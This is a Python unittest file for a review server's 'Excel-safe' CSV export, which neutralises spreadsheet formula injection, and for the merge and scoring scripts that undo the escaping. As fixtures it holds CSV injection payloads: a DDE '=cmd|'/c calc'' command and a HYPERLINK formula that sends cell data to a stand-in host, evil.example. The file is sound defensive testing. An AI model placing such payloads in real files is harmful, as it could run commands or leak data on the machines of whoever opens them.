"""Spreadsheet formula injection (CSV injection) in the server's CSV downloads, and the 'Excel-safe' variant.

Default exports stay the unmodified machine format. `?safe=1` (CLI `--excel-safe`) writes the header line `# excel_safe=1` and puts
one quote in front of every data cell that starts with = + - @ TAB CR LF (or a quote). scripts/analysis/merge_reviews.py and
scripts/analysis/score_annotations.py remove exactly that quote, but only for files that carry the header line.
Payloads are the ones from the security review."""
import contextlib
import csv
import io
import os
import subprocess
import sys
import unittest
from pathlib import Path

from cv_experiments import annotate, csvsafe
from cv_experiments import review_merge as RM
from review_server import export
from annotate_helpers import AnnotateCase
from server_helpers import ServerCase
from test_server_annotate_scoring import TestTwoUsersThroughTheApiScoredByTheUnchangedScript as ScoringBase
from test_server_export import load_script, read

from script_path import script_path  # noqa: E402
ROOT = Path(__file__).resolve().parent.parent
PAYLOADS = ["=cmd|'/c calc'!A1", '=HYPERLINK("http://evil.example/?x="&A1,"click")', "+1+1", "-2+3", "@SUM(1,1)", "\t=1+1", "\r=1+1", "\n=1+1",
            "'=already quoted", "'plain quote"]
TRIGGER = tuple(csvsafe.TRIGGERS)


class TestCsvSafeUnit(unittest.TestCase):
    def test_protect_only_formula_starts_and_round_trips_every_string(self):
        for p in PAYLOADS:
            q = csvsafe.protect(p)
            self.assertTrue(q.startswith("'"), p)
            self.assertFalse(q.startswith(TRIGGER), p)
            self.assertEqual(csvsafe.unprotect(q), p)
        for plain in ("", " ", "hello", "a=b", "x+y", "name - other", "Zoë", "1.5", "2026-01-01T00:00:00Z", "# comment"):
            self.assertEqual(csvsafe.protect(plain), plain)
            self.assertEqual(csvsafe.unprotect(csvsafe.protect(plain)), plain)
        self.assertEqual(csvsafe.protect(None), "")

    def test_split_header_and_marker(self):
        meta, body = csvsafe.split_header("# excel_safe=1\nts,reviewer\n1,2\n")
        self.assertTrue(csvsafe.is_safe(meta))
        self.assertEqual(body, "ts,reviewer\n1,2\n")
        self.assertFalse(csvsafe.is_safe(csvsafe.split_header("ts,reviewer\n")[0]))
        self.assertFalse(csvsafe.is_safe(csvsafe.split_header("# excel_safe=0\nts\n")[0]))
        self.assertTrue(csvsafe.is_safe(csvsafe.split_header("﻿# excel_safe=1\r\nts\r\n")[0]))


def parse_cells(text):
    """Data cells of a (safe or raw) review CSV, skipping the optional header line and the column header row."""
    lines = text.split("\n", 1)[1] if text.startswith("#") else text
    rows = list(csv.reader(io.StringIO(lines, newline="")))
    return rows[0], rows[1:]


class TestReviewExportSafe(ServerCase):
    def setUp(self):
        super().setUp()
        self.a, self.b = self.client_for("alice"), self.client_for("bob")
        for k, p in enumerate(PAYLOADS):
            self.assertEqual(self.decide(self.a, "pair", "P%03d" % k, "same", note=p).status_code, 200, p)
        self.assertEqual(self.decide(self.b, "label", "img02", "wrong", face_id="img02_0", corrected_name="=cmd|'/c calc'!A1", note="-1+1").status_code, 200)
        self.assertEqual(self.b.put("/api/comments/img03", json={"comment": "@SUM(A1)", "flag": True, "flag_note": "+evil", "flag_extra": "=x"}, headers=self.b.h).status_code, 200)
        self.adm = self.client_for("admin1")

    def test_default_download_is_unmodified_machine_format(self):
        r = self.adm.get("/api/admin/export.csv")
        self.assertEqual(r.status_code, 200)
        self.assertFalse(r.text.startswith("#"))
        self.assertNotIn("excel_safe", r.text)
        head, rows = parse_cells(r.text)
        self.assertEqual(head, RM.COLUMNS)
        notes = {row[head.index("note")] for row in rows}
        for p in PAYLOADS:
            self.assertIn(p, notes)  # untouched, so a spreadsheet WOULD run them: that is why the safe variant exists
        # byte-compatible with the previous writer
        recs = export.export_records(self.conn())
        buf = io.StringIO()
        w = csv.DictWriter(buf, RM.COLUMNS, extrasaction="ignore", lineterminator="\n")
        w.writeheader()
        w.writerows(recs)
        self.assertEqual(r.text, buf.getvalue())
        self.assertEqual(r.text, self.adm.get("/api/admin/export.csv?safe=0").text)

    def test_safe_download_neutralises_every_cell_and_marks_the_file(self):
        r = self.adm.get("/api/admin/export.csv?safe=1")
        self.assertEqual(r.status_code, 200)
        self.assertEqual(r.text.split("\n", 1)[0], "# excel_safe=1")
        self.assertIn("excel-safe", r.headers["content-disposition"])
        head, rows = parse_cells(r.text)
        self.assertEqual(head, RM.COLUMNS)
        self.assertGreaterEqual(len(rows), 10)
        for row in rows:
            for cell in row:
                self.assertFalse(cell.startswith(TRIGGER), repr(cell))  # nothing a spreadsheet would evaluate
        notes = {row[head.index("note")] for row in rows}
        for p in PAYLOADS:
            self.assertIn("'" + p, notes)
        self.assertIn("'=cmd|'/c calc'!A1", {row[head.index("corrected_name")] for row in rows})
        self.assertEqual(self.adm.get("/api/admin/export.csv?safe=2").status_code, 422)

    def test_only_admins_get_either_variant_and_the_download_is_audited(self):
        for q in ("", "?safe=1"):
            self.assertEqual(self.a.get("/api/admin/export.csv" + q).status_code, 403)
            self.assertEqual(self.new_client().get("/api/admin/export.csv" + q).status_code, 401)
        self.adm.get("/api/admin/export.csv?safe=1")
        c = self.conn()
        detail = c.execute("SELECT detail_json FROM audit_log WHERE action='export' ORDER BY id DESC LIMIT 1").fetchone()[0]
        c.close()
        self.assertIn('"safe": true', detail)

    def merged(self, text, name):
        d = self.tmp / name
        d.mkdir()
        (d / "export.csv").write_text(text, newline="")
        out = self.tmp / (name + "_out")
        with contextlib.redirect_stdout(io.StringIO()):
            rep = load_script("merge_reviews").main(["--in-dir", str(d), "--out-dir", str(out)])
        self.assertEqual(rep["skipped_files"], [])
        return rep, out

    def test_round_trip_through_merge_reviews_gives_identical_records(self):
        raw = self.adm.get("/api/admin/export.csv").text
        safe = self.adm.get("/api/admin/export.csv?safe=1").text
        rep_raw, out_raw = self.merged(raw, "raw")
        rep_safe, out_safe = self.merged(safe, "safe")
        strip = lambda rows: [{k: v for k, v in r.items() if k != "source_file"} for r in rows]  # noqa: E731
        a, b = strip(read(out_raw / "review_decisions.csv")), strip(read(out_safe / "review_decisions.csv"))
        self.assertEqual(a, b)
        self.assertEqual(rep_raw["n_records"], rep_safe["n_records"])
        notes = {r["note"] for r in b}
        for p in PAYLOADS:  # the original text came back, not the quoted one (merge_reviews reads text files with universal newlines: a lone CR is an LF, raw or safe alike)
            self.assertIn(p.replace("\r", "\n"), notes)
        for f in ("review_consensus.csv", "review_notes.csv", "review_agreement.csv"):
            self.assertEqual(read(out_raw / f), read(out_safe / f), f)

    def test_the_quote_is_removed_only_when_the_header_line_is_present(self):
        body = ",".join(RM.COLUMNS) + "\n" + ",".join(["2026-01-01T00:00:00.000Z", "zed", "pair", "P001", "same", "'hello", "", "", "", "0", "", "", "pkg"]) + "\n"
        d = self.tmp / "plain"
        d.mkdir()
        (d / "raw.csv").write_text(body)
        recs, infos, skipped = RM.read_exports(d)
        self.assertEqual([r["note"] for r in recs], ["'hello"])  # no header: left alone
        (d / "raw.csv").write_text("# excel_safe=1\n" + body)
        recs, _, _ = RM.read_exports(d)
        self.assertEqual([r["note"] for r in recs], ["hello"])
        (d / "raw.csv").write_text("# excel_safe=0\n" + body)
        self.assertEqual([r["note"] for r in RM.read_exports(d)[0]], ["'hello"])

    def test_cli_export_flag_and_merge_script(self):
        env = dict(os.environ, REVIEW_DATA_DIR=str(self.settings.data_dir), PYTHONPATH=str(ROOT))
        out = self.tmp / "cli"
        r = subprocess.run([sys.executable, "-m", "review_server", "export", "--out-dir", str(out), "--excel-safe"], env=env, capture_output=True, text=True, cwd=ROOT)
        self.assertEqual(r.returncode, 0, r.stderr)
        f = next(out.glob("*excel-safe.csv"))
        self.assertTrue(f.read_text().startswith("# excel_safe=1\n"))
        r = subprocess.run([sys.executable, str(script_path("merge_reviews.py")), "--in-dir", str(out), "--out-dir", str(self.tmp / "m")], capture_output=True, text=True, cwd=ROOT)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("=cmd|'/c calc'!A1", (self.tmp / "m" / "review_decisions.csv").read_text())


class TestAnnotateExportSafe(ScoringBase):
    """The scoring scenario of tests/test_server_annotate_scoring.py with hostile names/evidence on every manual box, downloaded
    as the Excel-safe variant and scored by the unchanged scorer: same numbers as with the raw files."""
    HOSTILE = [("=cmd|'/c calc'!A1", "+1+1"), ('=HYPERLINK("http://evil.example","x")', "-2+3"), ("@SUM(1,1)", "\t=1+1"), ("'quoted", "\r=2+2")]

    def man(self, iid, n, box):
        name, evid = self.HOSTILE[(n + len(iid)) % len(self.HOSTILE)]
        return self.manual(iid, n, box, person_name=name, evidence=evid)

    def export(self, user, mode, safe=True):
        r = self.adm.get("/api/admin/annotate/export.csv?user=%s&mode=%s%s" % (user, mode, "&safe=1" if safe else ""))
        self.assertEqual(r.status_code, 200)
        p = self.d / ("%s_%s%s.csv" % (user, mode, "_safe" if safe else "_raw"))
        p.write_bytes(r.content)
        return p

    def test_safe_files_have_the_marker_and_no_formula_cells(self):
        text = self.export("alice", "blind").read_bytes().decode("utf-8")
        self.assertIn("# excel_safe=1\r\n", text.split("image_id,face_id")[0])
        _, body = annotate.split_header(text)
        for row in csv.reader(io.StringIO(body, newline="")):
            for cell in row:
                self.assertFalse(cell.startswith(TRIGGER), repr(cell))
        raw = self.export("alice", "blind", safe=False).read_text()
        self.assertNotIn("excel_safe", raw)
        self.assertIn(",=cmd|'/c calc'!A1,", raw.replace("\r\n", "\n").replace('"', ""))  # the raw machine format carries the formula untouched

    def test_decode_gives_the_same_rows_for_raw_and_safe(self):
        for user in ("alice", "bob"):
            for mode in ("blind", "assisted"):
                m_safe, rows_safe = annotate.decode_csv(self.export(user, mode).read_text())
                m_raw, rows_raw = annotate.decode_csv(self.export(user, mode, safe=False).read_text())
                self.assertEqual(rows_safe, rows_raw)
                self.assertEqual(m_safe.pop("excel_safe"), "1")
                m_safe.pop("exported_at"), m_raw.pop("exported_at")
                self.assertEqual(m_safe, m_raw)
        names = {r["person_name"] for r in annotate.decode_csv(self.export("alice", "blind").read_text())[1]}
        self.assertTrue({"=cmd|'/c calc'!A1", "'quoted"} & names)

    def test_combined_export_safe(self):
        r = self.adm.get("/api/admin/annotate/export-combined.csv?safe=1")
        self.assertEqual(r.status_code, 200)
        head, body = r.text.split("image_id,face_id", 1)
        self.assertIn("# excel_safe=1", head)
        self.assertIn("# kind=combined", head)
        for row in csv.reader(io.StringIO("image_id,face_id" + body, newline="")):
            for cell in row:
                self.assertFalse(cell.startswith(TRIGGER), repr(cell))
        self.assertNotIn("excel_safe", self.adm.get("/api/admin/annotate/export-combined.csv").text)
        self.assertEqual(self.adm.get("/api/admin/annotate/export-combined.csv?safe=7").status_code, 422)
        self.assertEqual(self.new_client().get("/api/admin/annotate/export.csv?user=alice&mode=blind&safe=1").status_code, 401)


if __name__ == "__main__":
    unittest.main()
